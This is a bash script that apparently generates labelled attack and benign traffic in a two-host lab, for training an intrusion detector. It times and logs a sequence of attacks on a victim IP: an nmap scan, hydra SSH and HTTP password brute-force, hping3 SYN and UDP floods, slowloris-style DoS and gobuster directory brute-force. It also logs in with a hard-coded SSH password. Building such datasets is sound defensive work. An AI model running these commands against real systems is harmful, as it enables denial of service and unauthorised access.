#!/bin/bash
# run_round_v4.sh — v4 collection round.
# Goals vs run_round.sh:
#   A. UNBLOAT the TCP floods (scan 1000->~100 flows, synflood 2000->~100 flows)
#   B. ADD new protocols/layers: udpflood (UDP), slowloris (slow app-layer DoS), webattack (HTTP app-layer)
#   C. Realistic benign traffic: HTTP(80) + HTTPS(443) + DNS(53/udp) + SSH(22), not just port 80.
#
# Same log format as run_round.sh so the existing extractor/labeller works:
#   ~/round${R}_attack_log.csv  with header  label,start_ms,end_ms
#
# Attacker = this host (10.10.10.1).  Victim/target = 10.10.10.2.
# usage:  ./run_round_v4.sh 11
#
# GUARANTEED parts (A + plain HTTP/SSH normal) always run.
# BEST-EFFORT parts (udpflood, slowloris, webattack, HTTPS, DNS) auto-skip if the
# tool/service is missing, printing "[skip] ..." — the round never dies on a failed install.

set -u
R=${1:?usage: ./run_round_v4.sh <round_number>}
T=10.10.10.2
LOG=~/round${R}_attack_log.csv
echo "label,start_ms,end_ms" > "$LOG"

ms(){ date +%s%3N; }
have(){ command -v "$1" >/dev/null 2>&1; }

# wordlists (create tiny defaults if absent)
[ -f "$HOME/pw.txt" ]  || printf 'password\n123456\nadmin\nletmein\nSummer2024\n' > "$HOME/pw.txt"
[ -f "$HOME/web.txt" ] || printf 'admin\nlogin\nindex.html\nconfig\nbackup\nuploads\nphpmyadmin\n.git\nrobots.txt\nserver-status\n' > "$HOME/web.txt"

attack(){
  label=$1; shift
  sudo -v
  echo "[$(date +%T)] START $label"
  s=$(ms); "$@" >/dev/null 2>&1; e=$(ms)
  echo "$label,$s,$e" >> "$LOG"
  echo "[$(date +%T)] END   $label  ($(( (e - s) / 1000 ))s)"
}

# ---- C. realistic benign traffic: 80 + 443 + 53/udp + 22 ----
normal(){
  end=$(( $(date +%s) + $1 ))
  while [ $(date +%s) -lt $end ]; do
    case $((RANDOM % 5)) in
      0) curl -s  -o /dev/null http://$T/ ;;
      1) curl -s  -o /dev/null http://$T/page$RANDOM.html ;;
      2) curl -sk -o /dev/null https://$T/ 2>/dev/null ;;                         # 443 (victim: a2enmod ssl)
      3) have dig && dig +time=2 +tries=1 @$T host$RANDOM.lan >/dev/null 2>&1 ;;  # 53/udp (victim: dnsmasq)
      4) sshpass -p 'Summer2024' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 victim@$T 'uptime' >/dev/null 2>&1 ;;
    esac
    sleep $(( RANDOM % 3 + 1 ))
  done
}

echo "=== ROUND $R (v4) : attacker $(hostname) -> $T ==="
echo "[$(date +%T)] normal traffic (3 min)"; normal 180

# ---- A. GUARANTEED: unbloated TCP attacks ----
sleep 15; attack scan       nmap --top-ports 100 $T                      # ~100 flows (was nmap -p 1-1000 = ~1000)
sleep 15; attack bruteforce hydra -l victim -P "$HOME/pw.txt" -t 4 -f ssh://$T
sleep 15; attack synflood   sudo timeout 5 hping3 -S -p 80 -i u50000 $T  # ~100 flows, 5s (was 20s/-i u10000 = ~2000)

# ---- B. BEST-EFFORT: new protocols / layers ----
sleep 15
if have hping3; then
  attack udpflood sudo timeout 5 hping3 --udp -p 53 -i u50000 $T         # UDP, ~100 flows
else echo "[skip] udpflood: hping3 missing"; fi

sleep 15
if have slowhttptest; then
  attack slowloris slowhttptest -c 200 -H -i 10 -r 50 -u http://$T/ -l 60   # slow app-layer DoS
elif have slowloris; then
  attack slowloris slowloris -s 200 $T
else echo "[skip] slowloris: slowhttptest/slowloris missing  (apt-get install slowhttptest)"; fi

sleep 15
if have gobuster; then
  attack webattack gobuster dir -q -u http://$T/ -w "$HOME/web.txt" -t 10   # HTTP dir brute-force
elif have hydra; then
  attack webattack hydra -l admin -P "$HOME/pw.txt" -f $T http-get /admin/
else echo "[skip] webattack: gobuster/hydra missing"; fi

# ---- trailing benign traffic ----
sleep 15; echo "[$(date +%T)] normal traffic (2 min)"; normal 120

echo "[$(date +%T)] ROUND $R FINISHED  -> $LOG"
echo "--- $LOG ---"; cat "$LOG"
